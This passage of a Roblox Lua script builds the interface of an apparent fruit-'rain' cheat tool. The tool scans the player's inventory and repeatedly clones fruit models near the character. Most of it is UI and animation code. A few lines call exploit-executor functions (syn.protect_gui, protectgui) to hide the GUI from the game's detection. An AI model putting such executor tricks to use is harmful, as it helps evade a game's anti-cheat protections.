	ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
	DisplayOrder = 50,
	Parent = uiParent,
})
pcall(function() if syn and syn.protect_gui then syn.protect_gui(gui) end end)
pcall(function() if protectgui then protectgui(gui) end end)

local curHeight = CONFIG.Height
local IS_MOBILE = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled

local function computeLayout()
	local vs = gui.AbsoluteSize
	if vs.X <= 0 or vs.Y <= 0 then
		return 1, CONFIG.Height
	end
	local s = math.min((vs.X - 20) / CONFIG.Width, (vs.Y - 20) / CONFIG.MinHeight, CONFIG.MaxScale)
	if IS_MOBILE then
		s *= CONFIG.MobileScale
	end
	s = math.clamp(s, 0.4, CONFIG.MaxScale)
	local h = math.clamp((vs.Y - 20) / s, CONFIG.MinHeight, CONFIG.Height)
	return s, h
end

----------------------------------------------------------------------------------------------------
-- WINDOW
----------------------------------------------------------------------------------------------------
local window = new("Frame", {
	Name = "Window",
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromScale(0.5, 0.5),
	Size = UDim2.fromOffset(CONFIG.Width, CONFIG.Height),
	BackgroundTransparency = 1,
	Parent = gui,
})
local uiScale = new("UIScale", { Scale = 0, Parent = window })

local main = new("Frame", {
	Name = "Main",
	Size = UDim2.fromScale(1, 1),
	BackgroundColor3 = WHITE,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	Active = true,
	Parent = window,
}, { corner(18) })
local mainGrad = new("UIGradient", {
	Parent = main,
	Rotation = 125,
	Color = seq(0, BG1, 0.55, BG1:Lerp(BG2, 0.5), 1, BG2),
})

local border = new("UIStroke", { Parent = main, Thickness = 2, Color = WHITE })
local borderGrad = new("UIGradient", {
	Parent = border,
	Color = seq(0, ACC1, 0.33, ACC2, 0.66, ACC3, 1, ACC1),
})

local starField = new("Frame", {
	Parent = main,
	Position = UDim2.fromOffset(16, 16),
	Size = UDim2.new(1, -32, 1, -32),
	BackgroundTransparency = 1,
	ClipsDescendants = true,
	ZIndex = 0,
})
local stars = {}
for i = 1, 18 do
	local s = math.random(2, 4)
	local st = new("Frame", {
		Parent = starField,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(math.random(), math.random()),
		Size = UDim2.fromOffset(s, s),
		BackgroundColor3 = ({ ACC1, ACC3, WHITE })[i % 3 + 1],
		BackgroundTransparency = 0.6,
		BorderSizePixel = 0,
		ZIndex = 0,
	}, { corner() })
	table.insert(stars, { obj = st, speed = 1 + math.random() * 2.5, phase = math.random() * 6.28 })
end

----------------------------------------------------------------------------------------------------
-- TITLE BAR
----------------------------------------------------------------------------------------------------
local BAR_H = CONFIG.BarHeight

local bar = new("Frame", {
	Parent = main,
	Name = "TitleBar",
	Size = UDim2.new(1, 0, 0, BAR_H),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Active = true,
})
local barLine = new("Frame", {
	Parent = bar,
	AnchorPoint = Vector2.new(0, 1),
	Position = UDim2.fromScale(0, 1),
	Size = UDim2.new(1, 0, 0, 1),
	BackgroundColor3 = WHITE,
	BorderSizePixel = 0,
})
local barLineGrad = new("UIGradient", {
	Parent = barLine,
	Color = seq(0, ACC1, 0.5, ACC2, 1, ACC3),
	Transparency = nseq(0, 0.1, 0.5, 0.5, 1, 0.1),
})

local iconOrb = new("Frame", {
	Parent = bar,
	AnchorPoint = Vector2.new(0, 0.5),
	Position = UDim2.new(0, 10, 0.5, 0),
	Size = UDim2.fromOffset(30, 30),
	BackgroundColor3 = WHITE,
	BorderSizePixel = 0,
}, { corner(10) })
local iconOrbGrad = new("UIGradient", { Parent = iconOrb, Rotation = 45, Color = ColorSequence.new(ACC1, ACC2) })
iconOrb.ClipsDescendants = true
local iconLabel = label(iconOrb, {
	Size = UDim2.fromScale(1, 1),
	Text = "🌧️",
	TextScaled = true,
	TextXAlignment = Enum.TextXAlignment.Center,
	ZIndex = 3,
})
new("UIPadding", {
	Parent = iconLabel,
	PaddingTop = UDim.new(0, 3),
	PaddingBottom = UDim.new(0, 8),
	PaddingLeft = UDim.new(0, 4),
	PaddingRight = UDim.new(0, 4),
})
local iconScale = new("UIScale", { Parent = iconLabel })

local iconDrops = {}
for i = 1, 3 do
	local d = new("Frame", {
		Parent = iconOrb,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Size = UDim2.fromOffset(2, 5),
		BackgroundColor3 = rgb(170, 225, 255),
		BorderSizePixel = 0,
		ZIndex = 2,
	}, { corner() })
	iconDrops[i] = { obj = d, x = 0.32 + (i - 1) * 0.18, phase = (i - 1) / 3 }
end

local title = label(bar, {
	Position = UDim2.fromOffset(48, 5),
	Size = UDim2.new(1, -120, 0, 22),
	Text = CONFIG.Title,
	Font = Enum.Font.FredokaOne,
	TextSize = 21,
})
textStroke(0.25).Parent = title
local titleGrad = new("UIGradient", {
	Parent = title,
	Offset = Vector2.new(-1, 0),
	Color = seq(0, ACC1, 0.42, ACC1, 0.5, WHITE, 0.58, ACC3, 1, ACC3),
})
TweenService:Create(
	titleGrad,
	TweenInfo.new(2.4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
	{ Offset = Vector2.new(1, 0) }
):Play()

label(bar, {
	Position = UDim2.fromOffset(49, 27),
	Size = UDim2.new(1, -120, 0, 12),
	Text = CONFIG.Subtitle,
	Font = Enum.Font.GothamMedium,
	TextSize = 10,
	TextColor3 = SOFT,
})

local function iconButton(xOffset, hoverColor)
	local b = new("TextButton", {
		Parent = bar,
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, xOffset, 0.5, 0),
		Size = UDim2.fromOffset(28, 28),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.9,
		Text = "",
		AutoButtonColor = false,
		ClipsDescendants = true,
	}, { corner(9), stroke(WHITE, 1, 0.8) })
	local sc = new("UIScale", { Parent = b })
	bind(b.MouseEnter, function()
		tween(b, 0.2, { BackgroundColor3 = hoverColor, BackgroundTransparency = 0.15 })
		tween(sc, 0.25, { Scale = 1.08 }, Enum.EasingStyle.Back)
	end)
	bind(b.MouseLeave, function()
		tween(b, 0.2, { BackgroundColor3 = WHITE, BackgroundTransparency = 0.9 })
		tween(sc, 0.2, { Scale = 1 })
	end)
	return b, sc
end

local function iconBar(parent, w, h, rot)
	return new("Frame", {
		Parent = parent,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(w, h),
		Rotation = rot or 0,
		BackgroundColor3 = WHITE,
		BorderSizePixel = 0,
		ZIndex = 3,
	}, { corner(2) })
end

local closeBtn, closeScale = iconButton(-9, RED)
iconBar(closeBtn, 13, 2.5, 45)
iconBar(closeBtn, 13, 2.5, -45)

local minBtn, minScale = iconButton(-43, rgb(60, 110, 220))
local minLine = iconBar(minBtn, 12, 2.5, 0)
local maxBox = new("Frame", {
	Parent = minBtn,
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromScale(0.5, 0.5),
	Size = UDim2.fromOffset(10, 10),
	BackgroundTransparency = 1,
	Visible = false,
	ZIndex = 3,
}, { corner(3), new("UIStroke", { Color = WHITE, Thickness = 2 }) })

----------------------------------------------------------------------------------------------------
-- BODY
----------------------------------------------------------------------------------------------------
local FOOTER_H = 26

local body = new("Frame", {
	Parent = main,
	Name = "Body",
	Position = UDim2.fromOffset(0, BAR_H),
	Size = UDim2.new(1, 0, 1, -BAR_H),
	BackgroundTransparency = 1,
})

----------------------------------------------------------------------------------------------------
-- STATE
----------------------------------------------------------------------------------------------------
local selected = nil
local raining = false
local currentLogo = nil
local favs = {}
local currentFilter = "All"
local cards = {}
local rainbowStrokes = {}

----------------------------------------------------------------------------------------------------
-- PREVIEW CARD
----------------------------------------------------------------------------------------------------
local previewCard = new("Frame", {
	Parent = body,
	Name = "PreviewCard",
	Position = UDim2.fromOffset(10, 10),
	Size = UDim2.new(1, -20, 0, 104),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 0.94,
	BorderSizePixel = 0,
	ClipsDescendants = true,
}, { corner(14) })
local previewStroke = stroke(WHITE, 1, 0.82)
previewStroke.Parent = previewCard

local wash = new("Frame", {
	Parent = previewCard,
	Size = UDim2.fromScale(1, 1),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 0.82,
	BorderSizePixel = 0,
	ZIndex = 0,
}, { corner(14) })
local washGrad = new("UIGradient", {
	Parent = wash,
	Color = ColorSequence.new(ACC2, ACC2),
	Transparency = nseq(0, 0.2, 0.55, 1, 1, 1),
})

local previewHolder = new("Frame", {
	Parent = previewCard,
	AnchorPoint = Vector2.new(0, 0.5),
	Position = UDim2.new(0, 8, 0.5, 0),
	Size = UDim2.fromOffset(84, 84),
	BackgroundTransparency = 1,
	ClipsDescendants = false,
})

local glowDisk = new("Frame", {
	Parent = previewHolder,
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromScale(0.5, 0.5),
	Size = UDim2.fromOffset(74, 74),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 0.88,
	BorderSizePixel = 0,
}, { corner() })

local ring = new("Frame", {
	Parent = previewHolder,
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromScale(0.5, 0.5),
	Size = UDim2.fromOffset(80, 80),
	BackgroundTransparency = 1,
}, { corner() })
local ringStroke = new("UIStroke", { Parent = ring, Thickness = 2.5, Color = WHITE })
local ringGrad = new("UIGradient", {
	Parent = ringStroke,
	Color = ColorSequence.new(ACC1, ACC3),
	Transparency = nseq(0, 0, 0.55, 0.6, 1, 1),
})
local ring2 = new("Frame", {
	Parent = previewHolder,
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromScale(0.5, 0.5),
	Size = UDim2.fromOffset(72, 72),
	BackgroundTransparency = 1,
}, { corner() })
local ring2Stroke = new("UIStroke", { Parent = ring2, Thickness = 1.2, Color = WHITE, Transparency = 0.2 })
local ring2Grad = new("UIGradient", {
	Parent = ring2Stroke,
	Color = ColorSequence.new(ACC2, ACC3),
	Transparency = nseq(0, 1, 0.5, 0, 1, 1),
})

local orbiters = {}
for i = 1, 3 do
	local o = new("Frame", {
		Parent = previewHolder,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Size = UDim2.fromOffset(5, 5),
		BackgroundColor3 = ({ ACC1, ACC3, WHITE })[i],
		BorderSizePixel = 0,
		ZIndex = 5,
	}, { corner() })
	orbiters[i] = o
end

local placeholder = label(previewHolder, {
	Size = UDim2.fromScale(1, 1),
	Text = "?",
	Font = Enum.Font.FredokaOne,
	TextSize = 34,
	TextColor3 = SOFT,
	TextXAlignment = Enum.TextXAlignment.Center,
})

local nameLabel = label(previewCard, {
	Position = UDim2.fromOffset(100, 10),
	Size = UDim2.new(1, -140, 0, 20),
	Text = "Scanning...",
	Font = Enum.Font.FredokaOne,
	TextSize = 18,
	TextTruncate = Enum.TextTruncate.AtEnd,
})
textStroke(0.3).Parent = nameLabel

local rarityPill = new("TextLabel", {
	Parent = previewCard,
	Position = UDim2.fromOffset(100, 34),
	Size = UDim2.fromOffset(16, 18),
	AutomaticSize = Enum.AutomaticSize.X,
	BackgroundColor3 = SOFT,
	BackgroundTransparency = 0.8,
	Text = "SCANNING INV...",
	Font = Enum.Font.GothamBlack,
	TextSize = 9,
	TextColor3 = WHITE,
}, { corner(), new("UIPadding", { PaddingLeft = UDim.new(0, 8), PaddingRight = UDim.new(0, 8) }) })

local favBtn = new("TextButton", {
	Parent = previewCard,
	AnchorPoint = Vector2.new(1, 0),
	Position = UDim2.new(1, -8, 0, 8),
	Size = UDim2.fromOffset(26, 26),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 0.9,
	Text = "⭐",
	TextSize = 13,
	Font = Enum.Font.GothamBold,
	TextTransparency = 0.7,
	AutoButtonColor = false,
	Visible = false,
}, { corner(9), stroke(WHITE, 1, 0.8) })
local favScale = new("UIScale", { Parent = favBtn })

local function gradButton(parent, text, size, pos, textSize, c1, c2)
	local holder = new("Frame", {
		Parent = parent,
		Size = size,
		Position = pos,
		BackgroundColor3 = WHITE,
		BorderSizePixel = 0,
		ClipsDescendants = true,
	}, { corner(10), stroke(WHITE, 1, 0.65) })
	local grad = new("UIGradient", { Parent = holder, Color = ColorSequence.new(c1, c2) })
	local shine = new("Frame", {
		Parent = holder,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(-0.3, 0.5),
		Size = UDim2.new(0, 34, 1, -10),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.5,
		BorderSizePixel = 0,
		ZIndex = 2,
	}, { corner(), new("UIGradient", { Transparency = nseq(0, 1, 0.5, 0.2, 1, 1) }) })
	local btn = new("TextButton", {
		Parent = holder,
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		Text = text,
		Font = Enum.Font.FredokaOne,
		TextSize = textSize,
		TextColor3 = WHITE,
		AutoButtonColor = false,
		ZIndex = 3,
	}, { textStroke(0.35) })
	local sc = new("UIScale", { Parent = holder })
	bind(btn.MouseEnter, function()
		tween(sc, 0.25, { Scale = 1.04 }, Enum.EasingStyle.Back)
	end)
	bind(btn.MouseLeave, function()
		tween(sc, 0.2, { Scale = 1 })
	end)
	bind(btn.Activated, function()
		press(sc)
		pulse(holder, nil, 10)
	end)
	return { holder = holder, btn = btn, grad = grad, shine = shine, scale = sc }
end

local rainButton = gradButton(previewCard, "☔  RAIN", UDim2.new(1, -150, 0, 34), UDim2.fromOffset(100, 60), 15, ACC1, ACC2)
rainButton.btn.Name = "RainButton"
rainButton.holder.Name = "RainButtonHolder"

-- زر النرد (🎲) لإعادة الـ Scan في أي وقت
local scanDiceButton = gradButton(previewCard, "🎲", UDim2.fromOffset(38, 34), UDim2.new(1, -46, 0, 60), 17, ACC2, ACC3)

local function sweepShine(shine)
	shine.Position = UDim2.fromScale(-0.3, 0.5)
	tween(shine, 0.8, { Position = UDim2.fromScale(1.3, 0.5) }, Enum.EasingStyle.Sine)
end

----------------------------------------------------------------------------------------------------
-- SEARCH
----------------------------------------------------------------------------------------------------
local SEARCH_Y = 122
local searchFrame = new("Frame", {
	Parent = body,
	Position = UDim2.fromOffset(10, SEARCH_Y),
	Size = UDim2.new(1, -20, 0, 34),
	BackgroundColor3 = DARK,
	BackgroundTransparency = 0.25,
	BorderSizePixel = 0,
	ClipsDescendants = true,
}, { corner(11) })
local searchStroke = stroke(ACC2, 1.2, 0.5)
searchStroke.Parent = searchFrame

local focusBar = new("Frame", {
	Parent = searchFrame,
	AnchorPoint = Vector2.new(0.5, 1),
	Position = UDim2.fromScale(0.5, 1),
	Size = UDim2.new(0, 0, 0, 2),
	BackgroundColor3 = WHITE,
	BorderSizePixel = 0,
}, { new("UIGradient", { Color = seq(0, ACC1, 0.5, ACC2, 1, ACC3) }) })

label(searchFrame, {
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.new(0, 20, 1, 0),
	Text = "🔍",
	TextSize = 13,
	TextXAlignment = Enum.TextXAlignment.Center,
})
local searchBox = new("TextBox", {
	Parent = searchFrame,
	BackgroundTransparency = 1,
	Position = UDim2.fromOffset(32, 0),
	Size = UDim2.new(1, -64, 1, 0),
	Text = "",
	PlaceholderText = "Search scanned fruits...",
	PlaceholderColor3 = DIM,
	Font = Enum.Font.GothamMedium,
	TextSize = 13,
	TextColor3 = WHITE,
	ClearTextOnFocus = false,
	TextXAlignment = Enum.TextXAlignment.Left,
	TextTruncate = Enum.TextTruncate.AtEnd,
})
local clearBtn = new("TextButton", {
	Parent = searchFrame,
	AnchorPoint = Vector2.new(1, 0.5),
	Position = UDim2.new(1, -6, 0.5, 0),
	Size = UDim2.fromOffset(22, 22),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 0.86,
	Text = "",
	AutoButtonColor = false,
	Visible = false,
}, { corner() })
iconBar(clearBtn, 9, 2, 45)
iconBar(clearBtn, 9, 2, -45)

----------------------------------------------------------------------------------------------------
-- FILTER CHIPS
----------------------------------------------------------------------------------------------------
local CHIPS_Y = 164
local filterBar = new("ScrollingFrame", {
	Parent = body,
	Position = UDim2.fromOffset(10, CHIPS_Y),
	Size = UDim2.new(1, -20, 0, 24),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ScrollBarThickness = 0,
	CanvasSize = UDim2.new(),
	AutomaticCanvasSize = Enum.AutomaticSize.X,
	ScrollingDirection = Enum.ScrollingDirection.X,
}, {
	new("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		Padding = UDim.new(0, 5),
		SortOrder = Enum.SortOrder.LayoutOrder,
		VerticalAlignment = Enum.VerticalAlignment.Center,
	}),
})

local chips = {}
local function makeChip(key, text, tint, order)
	local w = textWidth(text, 11, Enum.Font.GothamBold) + 20
	local holder = new("Frame", {
		Parent = filterBar,
		Size = UDim2.fromOffset(w, 22),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.92,
		BorderSizePixel = 0,
		LayoutOrder = order,
		ClipsDescendants = true,
	}, { corner() })
	local fill = new("Frame", {
		Parent = holder,
		Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
	}, { corner() })
	local fg = new("UIGradient", { Parent = fill })
	local btn = new("TextButton", {
		Parent = holder,
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		Text = text,
		Font = Enum.Font.GothamBold,
		TextSize = 11,
		TextColor3 = tint or SOFT,
		AutoButtonColor = false,
		ZIndex = 3,
	})
	chips[key] = { holder = holder, fill = fill, grad = fg, btn = btn, tint = tint or SOFT }
end

makeChip("All", "All Scanned", nil, 1)
makeChip("Fav", "⭐ Fav", nil, 2)
for i, r in ipairs(RARITY_ORDER) do
	makeChip(r, r, RARITY[r], i + 2)
end

local function renderChips()
	for key, c in pairs(chips) do
		local on = key == currentFilter
		if on then
			if RARITY[key] then
				c.grad.Color = ColorSequence.new(RARITY[key], RARITY[key]:Lerp(rgb(15, 30, 80), 0.45))
			else
				c.grad.Color = ColorSequence.new(ACC1, ACC2)
			end
		end
		tween(c.fill, 0.25, { BackgroundTransparency = on and 0 or 1 })
		tween(c.btn, 0.25, { TextColor3 = on and WHITE or c.tint })
	end
end

----------------------------------------------------------------------------------------------------
-- GRID
----------------------------------------------------------------------------------------------------
local GRID_Y = 196
local grid = new("ScrollingFrame", {
	Parent = body,
	Position = UDim2.fromOffset(10, GRID_Y),
	Size = UDim2.new(1, -20, 1, -GRID_Y - FOOTER_H - 4),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ScrollBarThickness = 3,
	ScrollBarImageColor3 = ACC1,
	CanvasSize = UDim2.new(),
	AutomaticCanvasSize = Enum.AutomaticSize.Y,
	ScrollingDirection = Enum.ScrollingDirection.Y,
}, {
	new("UIGridLayout", {
		CellSize = UDim2.new(1 / 3, -6, 0, 88),
		CellPadding = UDim2.fromOffset(6, 6),
		SortOrder = Enum.SortOrder.LayoutOrder,
		HorizontalAlignment = Enum.HorizontalAlignment.Center,
	}),
	new("UIPadding", {
		PaddingTop = UDim.new(0, 4),
		PaddingBottom = UDim.new(0, 6),
		PaddingLeft = UDim.new(0, 2),
		PaddingRight = UDim.new(0, 6),
	}),
})

local noResult = new("Frame", {
	Parent = body,
	Position = UDim2.fromOffset(10, GRID_Y + 10),
	Size = UDim2.new(1, -20, 0, 70),
	BackgroundTransparency = 1,
	Visible = false,
})
label(noResult, {
	Size = UDim2.new(1, 0, 0, 28),
	Text = "📦",
	TextSize = 24,
	TextXAlignment = Enum.TextXAlignment.Center,
})
local noResultText = label(noResult, {
	Position = UDim2.fromOffset(0, 30),
	Size = UDim2.new(1, 0, 0, 16),
	Text = "Scanning inventory...",
	Font = Enum.Font.FredokaOne,
	TextSize = 15,
	TextXAlignment = Enum.TextXAlignment.Center,
})
local noResultSub = label(noResult, {
	Position = UDim2.fromOffset(0, 48),
	Size = UDim2.new(1, 0, 0, 14),
	Text = "Scanned fruits from your bag appear here",
	Font = Enum.Font.GothamMedium,
	TextSize = 11,
	TextColor3 = SOFT,
	TextXAlignment = Enum.TextXAlignment.Center,
})

----------------------------------------------------------------------------------------------------
-- FOOTER (with Clear 3D button)
----------------------------------------------------------------------------------------------------
local footer = new("Frame", {
	Parent = body,
	AnchorPoint = Vector2.new(0, 1),
	Position = UDim2.fromScale(0, 1),
	Size = UDim2.new(1, 0, 0, FOOTER_H),
	BackgroundColor3 = DARK,
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
})
new("Frame", {
	Parent = footer,
	Position = UDim2.fromOffset(12, 0),
	Size = UDim2.new(1, -24, 0, 1),
	BackgroundColor3 = WHITE,
	BackgroundTransparency = 0.9,
	BorderSizePixel = 0,
})
local liveDot = new("Frame", {
	Parent = footer,
	AnchorPoint = Vector2.new(0, 0.5),
	Position = UDim2.new(0, 12, 0.5, 0),
	Size = UDim2.fromOffset(6, 6),
	BackgroundColor3 = DIM,
	BorderSizePixel = 0,
}, { corner() })
local status = label(footer, {
	Position = UDim2.fromOffset(24, 0),
	Size = UDim2.new(1, -135, 1, 0),
	Text = "",
	Font = Enum.Font.GothamMedium,
	TextSize = 10,
	TextColor3 = SOFT,
	TextTruncate = Enum.TextTruncate.AtEnd,
})
local clearWorldBtn = new("TextButton", {
	Parent = footer,
	AnchorPoint = Vector2.new(1, 0.5),
	Position = UDim2.new(1, -66, 0.5, 0),
	Size = UDim2.fromOffset(48, 18),
	BackgroundColor3 = RED,
	BackgroundTransparency = 0.85,
	Text = "Clear 3D",
	Font = Enum.Font.GothamBold,
	TextSize = 9,
	TextColor3 = RED,
	AutoButtonColor = false,
}, { corner(5), stroke(RED, 1, 0.5) })

local favCounter = label(footer, {
	AnchorPoint = Vector2.new(1, 0),
	Position = UDim2.new(1, -12, 0, 0),
	Size = UDim2.fromOffset(50, FOOTER_H),
	Text = "⭐ 0",
	TextSize = 10,
	TextColor3 = rgb(255, 215, 90),
	TextXAlignment = Enum.TextXAlignment.Right,
})

----------------------------------------------------------------------------------------------------
-- TOASTS
----------------------------------------------------------------------------------------------------
local toastHolder = new("Frame", {
	Parent = gui,
	AnchorPoint = Vector2.new(0.5, 0),
	Position = UDim2.new(0.5, 0, 0, 56),
	Size = UDim2.fromOffset(260, 140),
	BackgroundTransparency = 1,
}, {
	new("UIListLayout", {
		Padding = UDim.new(0, 5),
		HorizontalAlignment = Enum.HorizontalAlignment.Center,
		SortOrder = Enum.SortOrder.LayoutOrder,
	}),
})
local toastScale = new("UIScale", { Parent = toastHolder })
local toastCount = 0

local function toast(text, color)
	toastCount += 1
	local items = {}
	for _, c in ipairs(toastHolder:GetChildren()) do
		if c:IsA("CanvasGroup") then
			table.insert(items, c)
		end
	end
	if #items >= 2 then
		items[1]:Destroy()
	end
	local w = math.min(260, textWidth(text, 12, Enum.Font.GothamBold) + 40)
	local g = new("CanvasGroup", {
		Parent = toastHolder,
		Size = UDim2.fromOffset(w, 32),
		BackgroundColor3 = rgb(10, 18, 40),
		BackgroundTransparency = 0.05,
		GroupTransparency = 1,
		LayoutOrder = toastCount,
	}, { corner(11), stroke(color or ACC1, 1.2, 0.2) })
	new("Frame", {
		Parent = g,
		Size = UDim2.new(0, 4, 1, 0),
		BackgroundColor3 = color or ACC1,
		BorderSizePixel = 0,
	})
	label(g, {
		Position = UDim2.fromOffset(14, 0),
		Size = UDim2.new(1, -20, 1, 0),
		Text = text,
		TextSize = 12,
		TextTruncate = Enum.TextTruncate.AtEnd,
	})
	local sc = new("UIScale", { Parent = g, Scale = 0.8 })
	tween(g, 0.3, { GroupTransparency = 0 })
	tween(sc, 0.45, { Scale = 1 }, Enum.EasingStyle.Back)
	task.delay(2, function()
		if g.Parent then
			tween(g, 0.3, { GroupTransparency = 1 })
			tween(sc, 0.3, { Scale = 0.85 })
			Debris:AddItem(g, 0.35)
		end
	end)
end

----------------------------------------------------------------------------------------------------
-- STATUS & 3D RAIN ENGINE
----------------------------------------------------------------------------------------------------
local rainGeneration = 0

local function getScannedCount()
	local n = 0
	for _ in pairs(ScannedCache) do
		n += 1
	end
	return n
end

local function favCount()
	local n = 0
	for _ in pairs(favs) do
		n += 1
	end
	return n
end

local function updateStatus(customText)
	if customText then
		status.Text = customText
	elseif isScanning then
		status.Text = "Scanning inventory..."
	elseif raining and selected then
		status.Text = "Raining 3D " .. selected.name
	elseif selected then
		status.Text = selected.name .. " ready to rain"
	else
		status.Text = getScannedCount() .. " scanned  •  tap one"
	end
	favCounter.Text = "⭐ " .. favCount()
end

local function trigger3DRain(fruitObj, isOn)
	rainGeneration += 1
	local gen = rainGeneration
	if not isOn or not fruitObj then
		return
	end

	task.spawn(function()
		local scanned = ScannedCache[fruitObj.name]
		if not scanned then
			for _, data in pairs(ScannedCache) do
				if data.display:lower() == fruitObj.name:lower() or (fruitObj.storageKey and data.storage:lower() == fruitObj.storageKey:lower()) then
					scanned = data
					break
				end
			end
		end

		if not scanned or not scanned.model then
			raining = false
			rainButton.btn.Text = "☔  RAIN"
			rainButton.grad.Color = ColorSequence.new(ACC1, ACC2)
			tween(liveDot, 0.3, { BackgroundColor3 = DIM })
			toast("❌  " .. fruitObj.name .. " not scanned", RED)
			updateStatus()
			return
		end

		toast("☔  Raining 3D " .. fruitObj.name .. "!", fruitObj.c1)
		updateStatus()

		while raining and rainGeneration == gen and gui.Parent do
			local char = plr.Character
			if char and char.PrimaryPart then
				local clone = scanned.model:Clone()
				clone.Name = scanned.display .. " Fruit"
				attachFruitDialogue(clone, scanned.storage, scanned.display)
				dropRainTool(clone, char.PrimaryPart.Position)
			end
			task.wait(0.85)
		end
	end)
end

----------------------------------------------------------------------------------------------------
-- PREVIEW EFFECTS
----------------------------------------------------------------------------------------------------
local function sparkleBurst(f)
	local cx, cy = 50, 52
	for i = 1, 12 do
		local s = new("Frame", {
			Parent = previewCard,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromOffset(cx, cy),
			Size = UDim2.fromOffset(6, 6),
			BackgroundColor3 = (i % 3 == 0) and WHITE or ((i % 2 == 0) and f.c1 or f.c2),
			BorderSizePixel = 0,
			ZIndex = 6,
		}, { corner() })
		local a = (i / 12) * math.pi * 2 + math.random() * 0.3
		local d = math.random(40, 62)
		tween(s, 0.6, {
			Position = UDim2.fromOffset(cx + math.cos(a) * d, cy + math.sin(a) * d),
			BackgroundTransparency = 1,
			Size = UDim2.fromOffset(2, 2),
		})
		Debris:AddItem(s, 0.65)
	end
end

local function wave(color)
	local w = new("Frame", {
		Parent = previewHolder,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(64, 64),
		BackgroundTransparency = 1,
	}, { corner() })
	local ws = new("UIStroke", { Parent = w, Color = color, Thickness = 1.5, Transparency = 0.2 })
	tween(w, 1.4, { Size = UDim2.fromOffset(118, 118) }, Enum.EasingStyle.Sine)
	tween(ws, 1.4, { Transparency = 1 }, Enum.EasingStyle.Sine)
	Debris:AddItem(w, 1.45)
end

local function flashCard(color)
	local fl = new("Frame", {
		Parent = previewCard,
		Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = color,
		BackgroundTransparency = 0.6,
		BorderSizePixel = 0,
		ZIndex = 7,
	}, { corner(14) })
	tween(fl, 0.45, { BackgroundTransparency = 1 })
	Debris:AddItem(fl, 0.5)
end

----------------------------------------------------------------------------------------------------
-- SELECT FRUIT
----------------------------------------------------------------------------------------------------
local function renderFav()
	if not selected then
		favBtn.Visible = false
		return
	end
	favBtn.Visible = true
	local on = favs[selected.name] == true
	tween(favBtn, 0.2, {
		TextTransparency = on and 0 or 0.7,
		BackgroundTransparency = on and 0.7 or 0.9,
	})
end

local function selectFruit(f, quick)
	if not f or selected == f then
		return
	end
	local wasRaining = raining
	selected = f
	placeholder.Visible = false

	if currentLogo then
		local o = currentLogo
		tween(o, quick and 0.1 or 0.2, { Size = UDim2.fromOffset(0, 0), Rotation = -120 }, Enum.EasingStyle.Back, Enum.EasingDirection.In)
		Debris:AddItem(o, quick and 0.12 or 0.22)
	end

	local logo = makeLogo(f, 64)
	logo.AnchorPoint = Vector2.new(0.5, 0.5)
	logo.Position = UDim2.fromScale(0.5, 0.5)
	logo.Size = UDim2.fromOffset(0, 0)
	logo.Rotation = 120
	logo.ZIndex = 4
	logo.Parent = previewHolder
	tween(logo, quick and 0.15 or 0.6, { Size = UDim2.fromOffset(64, 64), Rotation = 0 }, Enum.EasingStyle.Back)
	currentLogo = logo

	ringGrad.Color = ColorSequence.new(f.c1, f.c2)
	ring2Grad.Color = ColorSequence.new(f.c2, f.c1)
	orbiters[1].BackgroundColor3 = f.c1
	orbiters[2].BackgroundColor3 = f.c2
	tween(glowDisk, 0.3, { BackgroundColor3 = f.c1, BackgroundTransparency = 0.82 })
	washGrad.Color = ColorSequence.new(f.c1, f.c1)
	tween(previewStroke, 0.3, { Color = f.c1, Transparency = 0.4 })
	nameLabel.Text = f.name .. " Fruit"
	rarityPill.Text = string.upper(f.rarity)
	tween(rarityPill, 0.3, { BackgroundColor3 = RARITY[f.rarity] or SOFT, BackgroundTransparency = 0.1 })
	renderFav()

	if not quick then
		sparkleBurst(f)
		wave(f.c1)
		flashCard(f.c1)
	end

	for fr, c in pairs(cards) do
		local on = fr == f
		tween(c.stroke, 0.25, { Thickness = on and 2 or 1, Transparency = on and 0 or 0.6 })
		tween(c.btn, 0.25, { BackgroundTransparency = on and 0.82 or 0.94 })
		c.check.Visible = on
	end

	if wasRaining then
		trigger3DRain(f, true)
	end
	updateStatus()
end

----------------------------------------------------------------------------------------------------
-- FRUIT CARDS (Hidden until scanned from inventory)
